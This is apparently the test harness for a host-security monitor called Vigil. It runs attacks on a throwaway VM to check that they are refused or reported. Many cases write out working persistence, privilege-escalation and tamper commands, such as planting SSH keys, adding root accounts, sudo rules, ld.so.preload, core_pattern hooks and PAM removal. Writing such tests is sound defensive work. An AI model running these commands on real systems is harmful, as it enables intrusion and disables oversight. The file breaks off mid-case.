#!/usr/bin/env python3
"""The attack range: attacks that must fail or page, and work that must not.

    range.py armed            everything on a host that refuses
    range.py rehearsing       the same on a host that only records
    range.py laundering       a compromised root service, free to run any
                              program, tries to get others to act for it
    range.py care             what the owner does about it, and sabotage of
                              Vigil itself
    range.py armed --only X   only the cases whose name contains X
    range.py armed --keep     leave the machine running afterwards

It drives a disposable machine (vm.sh) as its owner would (laptop.sh), and
needs `make range-tools` first. Modes can run at the same time. Results
go to range/results/<mode>.json.
"""

import argparse
import datetime
import json
import os
import pathlib
import re
import subprocess
import sys
import time

HERE = pathlib.Path(__file__).resolve().parent
ROOT = HERE.parent
LAB = pathlib.Path(os.environ.get("VIGIL_LAB", pathlib.Path.home() / ".cache/vigil-lab"))
PORTS = {"armed": 22731, "rehearsing": 22732, "laundering": 22733, "care": 22734}
SECOND = 22735  # a second server, for the ones that watch each other
PATIENCE = 12  # seconds to wait for a page
STARTUP = 60  # seconds in which what a service does counts as its startup


class Failed(Exception):
    pass


def run(args, stdin=None, check=False, timeout=90):
    done = subprocess.run([str(a) for a in args], input=stdin, capture_output=True, text=True, timeout=timeout)
    if check and done.returncode:
        raise Failed(f"{' '.join(map(str, args))[:120]}: {done.returncode}\n{done.stdout[-800:]}{done.stderr[-800:]}")
    return done


class Lab:
    """The machine, seen as root, as its owner and as an intruder."""

    def __init__(self, mode):
        self.port = str(PORTS[mode])
        os.environ.update(VIGIL_RUN=str(LAB / mode), VIGIL_VM_PORT=self.port, VIGIL_SECOND_PORT=str(SECOND))

    def ssh(self, key, account, command=None, timeout=40):
        """A login that is not the owner's own."""
        return run(
            ["ssh", "-q", "-p", self.port, "-i", LAB / key, "-o", "IdentitiesOnly=yes", "-o", "StrictHostKeyChecking=no",
             "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=5", f"{account}@127.0.0.1", *([command] if command else [])],
            timeout=timeout)

    def vm(self, *args, **more):
        return run([HERE / "vm.sh", *args], **more)

    def root(self, command, check=True, timeout=90):
        """For the range itself: an approved login as root."""
        return self.vm("ssh", command, check=check, timeout=timeout)

    def owner(self, command, check=False, timeout=90):
        return self.vm("as", "deploy", command, check=check, timeout=timeout)

    def intruder(self, command, account="root"):
        return self.ssh("intruder", account, command)

    def robot(self):
        return self.ssh("robot", "tunnel")

    def vigil(self, *args, check=True):
        return run([HERE / "laptop.sh", "vigil", *args], check=check).stdout

    def ask(self, *args):
        return json.loads(self.vigil(*args, "--json"))

    def waiting(self):
        """Stories that made a sound and were not answered, by ID."""
        hosts = self.ask("status")["hosts"]
        return {story["id"]: story for host in hosts for story in host["waiting"] or []}

    def web(self, path, port=8080, **query):
        """A request to one of the victims, from outside its service."""
        command = f"busybox wget -T 8 -q -O - 'http://127.0.0.1:{port}{path}"
        if query:
            command += "?" + "&".join(f"{k}={quote(v)}" for k, v in query.items())
        return self.root(command + "'", check=False)


def quote(text):
    return "".join(c if c.isalnum() or c in "-_.~/" else f"%{ord(c):02X}" for c in text)


# --------------------------------------------------------------------------
# Cases. An attack returns whether it worked, work returns whether it did.

ATTACKS, WORK, LAUNDERING, CARE = [], [], [], []


def attack(name, armed="refused", rehearsing="page"):
    """armed and rehearsing say what must happen on such a host. "refused"
    means that the attack fails and the owner hears of it, "page" that the owner
    hears of it, and "learned" that a host still learning takes it for normal."""

    def add(function):
        ATTACKS.append({"name": name, "run": function, "armed": armed, "rehearsing": rehearsing})
        return function

    return add


def work(name):
    def add(function):
        WORK.append({"name": name, "run": function})
        return function

    return add


@attack("a stolen login adds a key to stay")
def _(lab):
    lab.intruder("echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFB x' >> /root/.ssh/authorized_keys")
    return "AAAAIEFBQUFB" in lab.root("cat /root/.ssh/authorized_keys").stdout


@attack("a key is added and gone again within a second")
def _(lab):
    lab.intruder("cp /root/.ssh/authorized_keys /tmp/k; echo '# x' >> /root/.ssh/authorized_keys && touch /tmp/worked; sleep 0.4; cat /tmp/k > /root/.ssh/authorized_keys")
    return lab.root("ls /tmp/worked", check=False).returncode == 0


@attack("a stolen key of the owner, used from elsewhere, goes for root")
def _(lab):
    # From the host itself, which can never vouch for anyone.
    key = (LAB / "key").read_text()
    lab.vm("ssh", "umask 077; cat > /root/stolen", stdin=key, check=True)
    done = lab.root("ssh -i /root/stolen -o StrictHostKeyChecking=no -o BatchMode=yes deploy@127.0.0.1 sudo -n id", check=False)
    return "uid=0" in done.stdout


@attack("a hole in the web application starts a shell")
def _(lab):
    return "uid=" in lab.web("/exec", c="id").stdout


@attack("a hole in the web application calls back with a shell")
def _(lab):
    lab.root("rm -f /tmp/caught; (echo 'id; exit'; sleep 3) | timeout 6 busybox nc -l -p 4444 > /tmp/caught 2>&1 &", check=False)
    time.sleep(0.5)
    lab.web("/reverse", to="172.17.0.1:4444")
    time.sleep(2)
    return "uid=" in lab.root("cat /tmp/caught", check=False).stdout


@attack("a miner is dropped into a container and started")
def _(lab):
    # A real program, so that nothing but its origin is wrong with it.
    done = lab.web("/copy", **{"from": "/bin/busybox", "to": "/tmp/busybox"})
    if "ok" not in done.stdout:
        raise Failed("the miner could not even be dropped: " + done.stdout + done.stderr)
    return "20" in lab.web("/run", p="/tmp/busybox", a="date").stdout


@attack("root in a host service leaves a setuid shell")
def _(lab):
    lab.web("/exec", 8081, c="cp /bin/dash /var/lib/tool; chmod 4755 /var/lib/tool")
    return lab.root("test -u /var/lib/tool", check=False).returncode == 0


@attack("root in a host service adds a second root account")
def _(lab):
    lab.web("/exec", 8081, c="echo 'support:x:0:0::/root:/bin/bash' >> /etc/passwd")
    return "support" in lab.root("cat /etc/passwd").stdout


@attack("root in a host service adds a sudo rule")
def _(lab):
    lab.web("/exec", 8081, c="echo 'www-data ALL=(ALL) NOPASSWD: ALL' > /etc/sudoers.d/www")
    return lab.root("ls /etc/sudoers.d/www", check=False).returncode == 0


@attack("root in a host service installs a unit")
def _(lab):
    lab.web("/exec", 8081, c="printf '[Service]\\nExecStart=/tmp/x\\n' > /etc/systemd/system/updater.service")
    return lab.root("ls /etc/systemd/system/updater.service", check=False).returncode == 0


@attack("root in a host service swaps the image of an application")
def _(lab):
    before = lab.root("docker inspect -f '{{.Image}}' shop-web-1").stdout
    lab.web("/exec", 8081, c="docker tag evil:1 shop:1 && docker rm -f shop-web-1 && docker run -d --name shop-web-1 --restart=always shop:1")
    after = lab.root("docker inspect -f '{{.Image}}' shop-web-1", check=False).stdout
    if before != after:
        lab.root("docker rm -f shop-web-1; docker tag good:1 shop:1; cd /srv/apps/shop && docker-compose up -d 2>/dev/null", check=False)
    return before != after


@attack("root in a host service lets passwords in")
def _(lab):
    lab.web("/exec", 8081, c="echo 'PasswordAuthentication yes' > /etc/ssh/sshd_config.d/00-x.conf")
    return lab.root("ls /etc/ssh/sshd_config.d/00-x.conf", check=False).returncode == 0


@attack("root in a host service loads a library into every program")
def _(lab):
    lab.web("/exec", 8081, c="echo /tmp/x.so > /etc/ld.so.preload")
    worked = lab.root("ls /etc/ld.so.preload", check=False).returncode == 0
    lab.root("rm -f /etc/ld.so.preload", check=False)
    return worked


@attack("root in a host service replaces a program that root runs")
def _(lab):
    lab.web("/exec", 8081, c="echo '#!/bin/sh' > /usr/local/bin/backup")
    return "tar" not in lab.root("cat /usr/local/bin/backup").stdout


@attack("root in a host service loads code into the kernel")
def _(lab):
    lab.web("/exec", 8081, c="modprobe dummy")
    return "dummy" in lab.root("lsmod").stdout


@attack("root in a host service rewrites Vigil's journal")
def _(lab):
    lab.web("/exec", 8081, c="for f in /var/lib/vigil/journal/*.entries; do sed -i 1d $f && touch /tmp/rewrote; done")
    return lab.root("ls /tmp/rewrote", check=False).returncode == 0


@attack("root in a host service starts a privileged container")
def _(lab):
    lab.web("/exec", 8081, c="docker run -d --name helper --privileged -v /:/host shop:1 /bin/sleep 60")
    worked = "helper" in lab.root("docker ps -a --format '{{.Names}}'").stdout
    lab.root("docker rm -f helper", check=False)
    return worked


@attack("root in a host service kills the sensor")
def _(lab):
    before = lab.root("systemctl show -p MainPID --value vigil-sensor").stdout
    lab.web("/exec", 8081, c="kill -9 " + before.strip())
    time.sleep(1)
    return lab.root("systemctl show -p MainPID --value vigil-sensor").stdout != before


@attack("someone gets in while the sensor is off", armed="page")
def _(lab):
    lab.root("systemctl stop vigil-sensor")
    lab.intruder("echo '* * * * * root /tmp/x' > /etc/cron.d/sync")
    lab.root("systemctl start vigil-sensor")
    # The login and the job are found separately, and both are told.
    time.sleep(6)
    return lab.root("ls /etc/cron.d/sync", check=False).returncode == 0


@attack("a service that never goes out calls the internet", rehearsing="learned")
def _(lab):
    return "ok" in lab.web("/connect", to="1.1.1.1:443").stdout


# Laundering. Each is a command that root in the panel runs, and one that
# tells whether it worked. Whatever is prepared is prepared by the owner.


def launder(name, command, check, prepare=""):
    LAUNDERING.append({"name": name, "command": command, "check": check, "prepare": prepare})


OWNED = "ls /var/lib/owned"
UNIT = "printf '[Service]\\nExecStart=/usr/bin/touch /var/lib/owned\\n'"

launder("systemd-run", "systemd-run --wait touch /var/lib/owned", OWNED)
launder("a unit over the system bus",
        "busctl call org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager StartTransientUnit "
        "'ssa(sv)a(sa(sv))' owned.service fail 1 ExecStart 'a(sasb)' 1 /usr/bin/touch 2 /usr/bin/touch /var/lib/owned false 0", OWNED)
launder("systemd-run in the systemd of root", "XDG_RUNTIME_DIR=/run/user/0 systemd-run --user --wait touch /var/lib/owned", OWNED)
launder("a drop-in for an existing unit", "mkdir -p /etc/systemd/system/cron.service.d; echo '[Service]' > /etc/systemd/system/cron.service.d/x.conf",
        "ls /etc/systemd/system/cron.service.d/x.conf")
launder("a unit in /run", UNIT + " > /run/systemd/system/owned.service", "ls /run/systemd/system/owned.service")
launder("Docker", "docker run --rm -v /:/host shop:1 /bin/sh -c 'echo > /host/var/lib/owned'", OWNED)
launder("containerd", "ctr version > /var/lib/owned.txt 2>&1", "grep -A3 Server /var/lib/owned.txt")
launder("at", "echo 'touch /var/lib/owned' | at now; sleep 1", OWNED)
launder("cron, in /etc/cron.d", "echo '* * * * * root touch /var/lib/owned' > /etc/cron.d/owned", "ls /etc/cron.d/owned")
launder("cron, as a crontab", "echo '* * * * * touch /var/lib/owned' | crontab -", "crontab -l")
launder("ssh to itself with a key of its own",
        "ssh-keygen -q -t ed25519 -N '' -f /var/lib/k; cat /var/lib/k.pub >> /root/.ssh/authorized_keys; "
        "ssh -i /var/lib/k -o StrictHostKeyChecking=no -o BatchMode=yes root@127.0.0.1 touch /root/owned", "ls /root/owned")
launder("the raw disk", "dd if=/dev/null of=/dev/vda conv=notrunc && touch /var/lib/owned", OWNED)
launder("a block device made elsewhere", "mknod /var/lib/disk b 254 0 && dd if=/dev/null of=/var/lib/disk conv=notrunc && touch /var/lib/owned", OWNED)
launder("a script that cron runs", "echo '#!/bin/sh' > /usr/local/bin/backup", "! grep tar /usr/local/bin/backup")
launder("a script in /srv that a timer runs", "echo 'touch /var/lib/owned' >> /srv/jobs/nightly", "grep owned /srv/jobs/nightly")
launder("the same script, replaced", "echo 'touch /var/lib/owned' > /srv/jobs/new; mv /srv/jobs/new /srv/jobs/nightly", "grep owned /srv/jobs/nightly")
launder("its whole folder, replaced", "cp -a /srv/jobs /srv/jobs2 && mv --exchange -T /srv/jobs2 /srv/jobs && touch /var/lib/owned", OWNED)
launder("log rotation", "echo '/var/log/x { postrotate' > /etc/logrotate.d/owned", "ls /etc/logrotate.d/owned")
launder("a package's own script", "echo 'touch /var/lib/owned' >> /var/lib/dpkg/info/cron.postinst", "grep owned /var/lib/dpkg/info/cron.postinst")
launder("a setting that every login reads", "echo 'touch /var/lib/owned' > /etc/profile.d/owned.sh", "ls /etc/profile.d/owned.sh")
launder("the owner's editor", "echo 'autocmd VimEnter * !touch /var/lib/owned' > /root/.vimrc", "ls /root/.vimrc")
launder("a hidden folder in the owner's home", "mkdir -p /root/.config/thing && touch /root/.config/thing/x", "ls /root/.config/thing/x")
launder("a Python module that everyone loads", "echo > /usr/lib/python3/dist-packages/owned.pth", "ls /usr/lib/python3/dist-packages/owned.pth")
launder("a second name for a program", "ln /usr/bin/busybox /var/lib/tool && echo x >> /var/lib/tool", "ls /var/lib/tool")
launder("a copy of /etc in its place", "cp -a /etc /srv/etc && mv --exchange -T /srv/etc /etc && touch /var/lib/owned", OWNED)
launder("a mount over /etc/cron.d", "mkdir -p /srv/jobs3; mount --bind /srv/jobs3 /etc/cron.d", "findmnt /etc/cron.d")
launder("a mount in a view of its own that spreads",
        "python3 -c 'import os; os.unshare(os.CLONE_NEWNS); os.execvp(\"mount\", [\"mount\", \"--bind\", \"/srv\", \"/etc/cron.d\"])'", "findmnt /etc/cron.d")
launder("the owner's agent", "echo hello | socat -t2 - UNIX-CONNECT:/tmp/agent | grep hello > /var/lib/owned.txt", "grep hello /var/lib/owned.txt",
        prepare="rm -f /tmp/agent; setsid socat UNIX-LISTEN:/tmp/agent,fork EXEC:cat >/dev/null 2>&1 < /dev/null &")
launder("the owner's terminal",
        "python3 -c 'import fcntl, glob, os\nfor t in glob.glob(\"/dev/pts/[0-9]*\"):\n  fcntl.ioctl(os.open(t, os.O_RDWR), 0x5412, b\"x\")\n  open(\"/var/lib/owned\", \"w\")'",
        OWNED, prepare="setsid script -qc 'sleep 30' /dev/null >/dev/null 2>&1 < /dev/null &")
launder("looking into another process", "python3 -c 'open(\"/proc/1/mem\", \"r+b\"); open(\"/var/lib/owned\", \"w\")'", OWNED)
launder("the program for core dumps", "echo '|/var/lib/x' > /proc/sys/kernel/core_pattern", "grep /var/lib/x /proc/sys/kernel/core_pattern")
launder("an interpreter for every program",
        "mount -t binfmt_misc none /proc/sys/fs/binfmt_misc 2>/dev/null; echo ':owned:M::#!::/usr/bin/true:' > /proc/sys/fs/binfmt_misc/register",
        "ls /proc/sys/fs/binfmt_misc/owned", prepare="ls /proc/sys/fs/binfmt_misc >/dev/null")
launder("a program with powers of its own",
        "cp /usr/bin/python3 /var/lib/py; python3 -c 'import os; os.setxattr(\"/var/lib/py\", \"security.capability\", "
        "bytes.fromhex(\"0100000280000000000000000000000000000000\"))' && touch /var/lib/owned", OWNED)
launder("Docker's own notes about a container", "for f in /var/lib/docker/containers/*/hostconfig.json; do echo >> $f && touch /var/lib/owned; done", OWNED)
launder("the systemd bus address of a user", "busctl --address=unix:path=/run/user/0/bus list && touch /var/lib/owned", OWNED)
launder("stopping Vigil", "systemctl stop vigil-sensor", "! systemctl is-active vigil-sensor")
launder("pausing Vigil", "echo 1 > /sys/fs/cgroup/system.slice/vigil-sensor.service/cgroup.freeze",
        "grep 1 /sys/fs/cgroup/system.slice/vigil-sensor.service/cgroup.freeze")
launder("taking Vigil out of the kernel", "rm -rf /sys/fs/bpf/vigil; vigil unload", "! ls /sys/fs/bpf/vigil/links/*on_open*")
launder("telling Vigil another owner", "echo 'owner = \"x\"' >> /etc/vigil/vigil.toml", "grep 'owner = .x' /etc/vigil/vigil.toml")
# A rule rests when Vigil lacks what it goes by. None of these may bring that about.
launder("taking the login helper out of PAM", "sed -i '/vigil session/d' /etc/pam.d/sshd", "! grep 'vigil session' /etc/pam.d/sshd")
launder("another file in the place of PAM's", "grep -v 'vigil session' /etc/pam.d/sshd > /etc/pam.d/new; mv /etc/pam.d/new /etc/pam.d/sshd",
        "! grep 'vigil session' /etc/pam.d/sshd")
launder("a login helper that cannot start", "chmod 644 /usr/bin/vigil", "! test -x /usr/bin/vigil")
launder("no login helper", "rm -f /usr/bin/vigil", "! test -e /usr/bin/vigil")
launder("an SSH server without PAM", "echo 'UsePAM no' > /etc/ssh/sshd_config.d/00-owned.conf", "ls /etc/ssh/sshd_config.d/00-owned.conf")
launder("making the sensor forget", "echo x > /var/lib/vigil/sensor/state.json && touch /var/lib/owned", OWNED)
launder("spoiling the journal", "for f in /var/lib/vigil/journal/*.entries; do echo x >> $f && touch /var/lib/owned; done", OWNED)
launder("spoiling what the node keeps", "echo x >> /var/lib/vigil/node/node.db && touch /var/lib/owned", OWNED)
launder("another host in the place of a known one", "echo x > /var/lib/vigil/node/known_hosts && touch /var/lib/owned", OWNED)
launder("ending the node, so that nobody is told", "pkill -9 -f '[v]igil node$' && touch /var/lib/owned", OWNED)
launder("a link into Vigil", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEFB x' >> /etc/vigil/links", "grep IEFB /etc/vigil/links")


# Care: what the owner can do about a story, and what happens when somebody or
# something goes for Vigil itself. Each function raises or returns False when
# it does not hold.


def care(name):
    def add(function):
        CARE.append({"name": name, "run": function})
        return function

    return add


def until(check, limit=20):
    """Wait for something to become true."""
    for _ in range(limit * 4):
        got = check()
        if got:
            return got
        time.sleep(0.25)
    return False


def heard(lab, host="web-1"):
    """Seconds since the laptop last heard from a host's sensor."""
    for one in lab.ask("status")["hosts"]:
        if one["name"] == host:
            at = one["heard"].get("at")
            return time.time() - datetime.datetime.fromisoformat(at).timestamp() if at else 1e9
    return 1e9


def works(lab):
    """The host does its work, its owner gets in, and it still refuses."""
    if lab.owner("sudo id -u").stdout.strip() != "0":
        raise Failed("the owner cannot get in")
    if "welcome" not in lab.web("/").stdout:
        raise Failed("the shop is down")
    lab.root("rm -f /etc/cron.d/check")
    lab.web("/exec", 8081, c="echo '* * * * * root true' > /etc/cron.d/check")
    if lab.root("ls /etc/cron.d/check", check=False).returncode == 0:
        raise Failed("nothing is refused any more")
    return True


def told(lab, code):
    """Wait for a story that gives this reason."""
    if not until(lambda: any(r["code"] == code for s in lab.waiting().values() for r in s["reasons"])):
        raise Failed("nobody is told")


def answer_all(lab):
    for story in lab.waiting():
        lab.vigil("mine", story)


@care("the doctor finds nothing wrong")
def _(lab):
    laptop = run([HERE / "laptop.sh", "vigil", "doctor"])
    host = lab.owner("sudo vigil doctor")
    # A host without a way to send messages is all it may complain about.
    wrong = [line for line in (laptop.stdout + host.stdout).splitlines() if "✗" in line and "no way to reach you" not in line]
    if wrong or "recognised as the owner" not in host.stdout:
        raise Failed(laptop.stdout + host.stdout)
    return True


@care("an intruder is paused and let go on")
def _(lab):
    lab.intruder("nohup sh -c 'i=0; while :; do i=$((i+1)); echo $i > /tmp/count; sleep 0.1; done' >/dev/null 2>&1 &")
    story = until(lambda: next(iter(lab.waiting()), None))
    count = lambda: lab.root("cat /tmp/count").stdout
    lab.vigil("freeze", story)
    first = count()
    time.sleep(1.5)
    if count() != first:
        raise Failed("the intruder's process goes on")
    lab.vigil("thaw", story)
    time.sleep(1)
    lab.vigil("intruder", story)
    moved = count() != first
    lab.root("pkill -f /tmp/count", check=False)
    return moved


@care("what an intruder changed is put back")
def _(lab):
    try:
        # On a busy machine the confirmation can take longer than vigil waits.
        if not until(lambda: "nothing is refused" in lab.vigil("rehearse", "web-1"), 3):
            raise Failed("the host does not confirm that it rehearses")
        return undone(lab)
    finally:
        lab.vigil("arm", "web-1", "--confirm")
        time.sleep(1.5)


def undone(lab):
    time.sleep(1.5)
    before = lab.root("sha256sum /root/.ssh/authorized_keys /etc/passwd; ls /etc/cron.d").stdout
    lab.intruder("echo 'ssh-ed25519 AAAA x' >> /root/.ssh/authorized_keys; echo 'x:x:0:0::/:/bin/sh' >> /etc/passwd; echo '* * * * * root x' > /etc/cron.d/x")
    story = until(lambda: next(iter(lab.waiting()), None))
    time.sleep(1)
    if before == lab.root("sha256sum /root/.ssh/authorized_keys /etc/passwd; ls /etc/cron.d").stdout:
        raise Failed("a rehearsing host refused the changes")
    shown = lab.vigil("undo", story)
    if "/etc/cron.d/x" not in shown:
        raise Failed("it does not show what it would put back: " + shown)
    lab.vigil("undo", story, "--confirm")
    after = lab.root("sha256sum /root/.ssh/authorized_keys /etc/passwd; ls /etc/cron.d").stdout
    lab.vigil("intruder", story)
    return before == after


@care("a service gets to deploy once the owner says so")
def _(lab):
    lab.root("""mkdir -p /srv/apps/courier && docker run -d --name courier --restart unless-stopped \\
        -e PATH=/usr/bin:/bin -v /var/run/docker.sock:/var/run/docker.sock -v /usr:/usr:ro -v /lib64:/lib64:ro -v /lib:/lib:ro \\
        -v /srv/apps/courier:/work shop:1 /bin/sh -c \\
        'while true; do if [ -e /work/next ]; then rm /work/next; docker ps >/work/out 2>&1; mv /work/out /work/done; fi; sleep 0.5; done'""")

    def deploys():
        lab.root("rm -f /srv/apps/courier/done; touch /srv/apps/courier/next")
        return "CONTAINER ID" in until(lambda: lab.root("cat /srv/apps/courier/done 2>/dev/null", check=False).stdout)

    try:
        if deploys():
            raise Failed("it reaches Docker before the owner said so")
        if not until(lambda: lab.waiting()):
            raise Failed("the owner does not hear that it tried")
        answer_all(lab)
        lab.vigil("deployer", "web-1", "courier")
        if not until(deploys, 10):
            raise Failed("the owner's word does not let it deploy")
        time.sleep(PATIENCE)
        return not lab.waiting()
    finally:
        lab.root("docker rm -f courier; rm -rf /srv/apps/courier", check=False)
        answer_all(lab)


@care("the recovery code lets the owner back in")
def _(lab):
    # The owner with a key that nobody approved.
    if lab.intruder("sudo -n id -u").stdout.strip() == "0":
        raise Failed("a stranger may use sudo")
    wrong = lab.intruder("echo wrong-code | vigil recover")
    time.sleep(3.2)
    right = lab.intruder(f"echo {lab.recovery} | vigil recover && sudo -n id -u")
    for story in lab.waiting():
        lab.vigil("mine", story)
    # The hour ends with the sensor's memory of it.
    lab.root("systemctl restart vigil-sensor; sleep 2")
    return wrong.returncode != 0 and right.stdout.strip().endswith("0")


@care("the host proves itself, by its own lists and by the packages")
def _(lab):
    quick = lab.vigil("prove", "web-1")
    if "/usr/local/bin/backup" not in quick or "Nothing explains" not in quick:
        raise Failed("what the range installed is not found: " + quick)
    lab.vigil("prove", "web-1", "--accept")
    again = lab.vigil("prove", "web-1")
    if "Everything else has an explanation" not in again:
        raise Failed("what was accepted is found again: " + again)
    # An intruder who changes a program and the list that would show it.
    lab.root("cp -p /usr/bin/busybox /root/busybox; cp -p /var/lib/dpkg/info/busybox-static.md5sums /root/list; echo >> /usr/bin/busybox; "
             "sed -i \"s#^[0-9a-f]*  usr/bin/busybox#$(md5sum < /usr/bin/busybox | cut -d' ' -f1)  usr/bin/busybox#\" /var/lib/dpkg/info/busybox-static.md5sums")
    if "/usr/bin/busybox" in lab.vigil("prove", "web-1"):
        raise Failed("the host's own list was not fooled, so this shows nothing")
    done = run([HERE / "laptop.sh", "vigil", "prove", "web-1", "--deep"], timeout=600)
    lab.root("cp -p /root/busybox /usr/bin/busybox; cp -p /root/list /var/lib/dpkg/info/busybox-static.md5sums")
    deep = done.stdout.split("Compared with the packages themselves")[-1]
    if "/usr/bin/busybox" not in deep or deep.count("is not what") != 1:
        raise Failed((done.stdout + done.stderr)[-1500:])
    return True


@care("the sensor is killed")
def _(lab):
    lab.root("systemctl kill -s KILL vigil-sensor")
    if not until(lambda: lab.root("systemctl is-active vigil-sensor", check=False).returncode == 0):
        raise Failed("it does not come back")
    return works(lab)


@care("the sensor hangs")
def _(lab):
    lab.root("kill -STOP $(systemctl show -P MainPID vigil-sensor)")
    began = time.time()
    if lab.owner("sudo id -u", timeout=60).stdout.strip() != "0":
        raise Failed("the owner cannot get in while the sensor hangs")
    waited = time.time() - began
    # systemd notices before the rules let go.
    if not until(lambda: heard(lab) < 20 and time.time() - began > 30, 90) or waited > 25:
        raise Failed(f"a login took {waited:.0f} s, and the sensor was last heard {heard(lab):.0f} s ago")
    return works(lab)


@care("the sensor is stopped in order")
def _(lab):
    # As for an upgrade. Nobody can be labelled from here on, so the rules let
    # go at once and not after a minute.
    lab.root("systemctl stop vigil-sensor")
    lab.web("/exec", 8081, c="touch /etc/cron.d/stopped")
    free = lab.root("rm /etc/cron.d/stopped", check=False).returncode == 0
    lab.root("systemctl start vigil-sensor")
    time.sleep(3)
    answer_all(lab)
    return free and works(lab)


@care("the sensor is gone for good")
def _(lab):
    # Killed, and kept from coming back, so that nobody says goodbye.
    lab.root("mkdir -p /run/systemd/system/vigil-sensor.service.d; printf '[Service]\\nRestart=no\\n' > /run/systemd/system/vigil-sensor.service.d/x.conf; "
             "systemctl daemon-reload; systemctl kill -s KILL vigil-sensor")
    time.sleep(62)
    lab.web("/exec", 8081, c="echo '* * * * * root true' > /etc/cron.d/check")
    let_go = lab.root("ls /etc/cron.d/check", check=False).returncode == 0
    lab.root("rm -rf /etc/cron.d/check /run/systemd/system/vigil-sensor.service.d; systemctl daemon-reload; systemctl restart vigil-sensor; sleep 4")
    if not let_go:
        raise Failed("the rules did not let go after a minute")
    return works(lab)


@care("the disk is full")
def _(lab):
    lab.root("fallocate -l $(($(df --output=avail -B1 / | tail -1) - 1000000)) /srv/full 2>/dev/null; dd if=/dev/zero of=/srv/full2 bs=1M 2>/dev/null; df -h / | tail -1", check=False)
    lab.owner("sudo touch /etc/shop-full", check=False)
    inside = lab.owner("sudo id -u").stdout.strip() == "0"
    time.sleep(3)
    lab.root("rm -f /srv/full /srv/full2")
    if not inside:
        raise Failed("the owner cannot get in with a full disk")
    lab.owner("echo x | sudo tee /etc/shop-after")
    if not until(lambda: "shop-after" in lab.vigil("log", "web-1", "--since", "1h"), 30):
        raise Failed("the journal did not go on")
    return works(lab)


@care("the memory runs out")
def _(lab):
    lab.root("systemd-run -q -u hog -p MemorySwapMax=0 python3 -c 'x=[]\nwhile True: x.append(bytearray(8<<20))'; sleep 6; systemctl reset-failed hog", check=False)
    until(lambda: lab.root("systemctl is-active vigil-sensor", check=False).returncode == 0, 20)
    time.sleep(2)
    return works(lab)


@care("the sensor's memory is overwritten")
def _(lab):
    lab.root("systemctl stop vigil-sensor; echo garbage > /var/lib/vigil/sensor/state.json; systemctl start vigil-sensor; sleep 5")
    # What it learned is gone. What the host does every day must go on, and
    # rules that go by habits wait for the owner to arm them again.
    told(lab, "rules-rest")
    if lab.root("systemctl start renew.service", check=False).returncode:
        raise Failed("a job that runs every day is refused")
    if not until(lambda: "3 of 8 rules armed" in lab.vigil()):
        raise Failed("the host is said to be something else: " + lab.vigil())
    # The nightly job, which runs every minute here, is learned again.
    until(lambda: "\ncron\n" in lab.vigil("habits", "web-1"), 70)
    lab.vigil("arm", "web-1", "--confirm")
    if not until(lambda: "rules armed" not in lab.vigil()):
        raise Failed("arming again changes nothing: " + lab.vigil())
    answer_all(lab)
    return works(lab)


@care("the login helper is lost")
def _(lab):
    # As when an upgrade of the SSH server brings its own settings for PAM.
    lab.root("cp -p /etc/pam.d/sshd /root/pam; sed -i '/vigil session/d' /etc/pam.d/sshd; sleep 3")
    try:
        if lab.owner("sudo id -u").stdout.strip() != "0":
            raise Failed("the owner is kept out")
        told(lab, "rules-rest")
    finally:
        lab.root("cat /root/pam > /etc/pam.d/sshd; sleep 3")
    if lab.intruder("sudo -n id -u").stdout.strip() == "0":
        raise Failed("a stranger is not refused any more")
    answer_all(lab)
    return works(lab)


@care("the journal is overwritten")
def _(lab):
    lab.root("systemctl stop vigil-sensor; for f in /var/lib/vigil/journal/*.entries; do echo garbage > $f; done; systemctl start vigil-sensor")
    told(lab, "journal-damaged")
    answer_all(lab)
    return works(lab)


@care("the package takes over, is upgraded and is removed")
def _(lab):
    package = next(iter(sorted((ROOT / "dist").glob("vigil_*_amd64.deb"))), None)
    if package is None:
        raise Failed("build it first: make dist VERSION=0.1.0")
    lab.vm("push", package, "/root/vigil.deb", check=True)
    for _ in range(2):
        lab.owner("sudo dpkg -i /root/vigil.deb", check=True)
        until(lambda: heard(lab) < 15)
        works(lab)
    where = lab.root("systemctl show -P FragmentPath vigil-sensor").stdout.strip()
    if where != "/usr/lib/systemd/system/vigil-sensor.service":
        raise Failed("the service still comes from " + where)
    lab.owner("sudo dpkg -r vigil", check=True)
    left = lab.root("ls /sys/fs/bpf/vigil /usr/bin/vigil /etc/ssh/sshd_config.d/60-vigil.conf 2>/dev/null; grep vigil /etc/pam.d/sshd; systemctl is-active vigil-sensor", check=False).stdout
    if left.strip() != "inactive" or lab.owner("sudo id -u").stdout.strip() != "0":
        raise Failed("something is left behind: " + left)
    lab.owner("sudo dpkg -i /root/vigil.deb", check=True)
    # The code that the owner wrote down goes on working.
    if "Recovery code:" in lab.vigil("enroll", "web-1", "web-1", "--confirm"):
        raise Failed("setting it up again made another recovery code")
    # An update is nobody's attack. What was tried before has to be told and
    # answered first.
    until(lambda: heard(lab) < 15, 60)
    time.sleep(8)
    answer_all(lab)
    lab.vigil("enroll", "web-1", "web-1", "--confirm")
    time.sleep(8)
    if lab.waiting():
        raise Failed("an update raised an alarm: " + lab.vigil())
    return bool(until(lambda: heard(lab) < 15, 60)) and works(lab)


@care("two servers watch each other")
def _(lab):
    second = dict(os.environ, VIGIL_RUN=str(LAB / "care-second"), VIGIL_VM_PORT=str(SECOND))
    vm = lambda *args: subprocess.run([str(HERE / "vm.sh"), *args], env=second, capture_output=True, text=True, timeout=150)
    try:
        started = vm("start")
        if started.returncode:
            raise Failed(started.stderr)
        lab.vigil("enroll", "db-1", "db-1", "--confirm")
        run([HERE / "laptop.sh", "node"], check=True)
        until(lambda: heard(lab, "db-1") < 15, 60)
        lab.vigil("connect", "web-1", "db-1", f"ssh://vigil@10.0.2.2:{SECOND}")
        # The laptop goes to sleep. Only the servers are left.
        copied = lambda: lab.root("sudo vigil status --json", check=False).stdout
        if not until(lambda: '"db-1"' in copied(), 60):
            raise Failed("web-1 knows nothing of db-1: " + copied()[-600:])
        run([HERE / "laptop.sh", "stop"])
        time.sleep(3)
        hosts = {h["name"]: h for h in json.loads(copied())["hosts"]}
        if not hosts["db-1"]["heard"]["linked"]:
            raise Failed(f"web-1 is not linked: {hosts['db-1']['heard']}")
